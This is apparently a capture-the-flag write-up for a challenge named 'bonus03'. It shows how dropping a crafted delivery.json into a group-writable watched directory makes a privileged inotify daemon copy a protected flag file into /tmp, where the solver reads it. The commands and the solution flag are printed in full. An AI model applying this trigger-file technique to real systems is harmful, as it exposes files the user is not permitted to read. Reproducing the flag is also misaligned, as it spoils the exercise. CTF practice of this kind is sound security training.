# bonus03

Flag: `mof3b3iud5c3p35bsv9aua0bj`

**Step 1.** Look at the service and the watched directory:

```bash
systemctl cat cic.service
ls -ld /var/spool/cic
# drwxrwxr-s flagbonus03 cic_grp
```

**What we find.** `cic` runs as `flagbonus03` and uses `inotify` on
`/var/spool/cic`. The setgid bit on that directory means new files land
in group `cic_grp`, which we are in.

**Step 2.** The binary is not readable to us. Extract it through the
bonus05 primitive and look at strings:

```
inotify_add_watch
/var/spool/cic
delivery.json
"action":"report"
"action": "report"
/home/flagbonus03/.flag
/tmp/cic_report
```

The daemon reacts to a file named `delivery.json` containing an
`"action":"report"` field. On that trigger it reads the flag and writes
to `/tmp/cic_report`.

**Step 3.** Drop the trigger and read the result:

```bash
echo '{"action":"report"}' > /var/spool/cic/delivery.json
sleep 3
cat /tmp/cic_report
# mof3b3iud5c3p35bsv9aua0bj
```
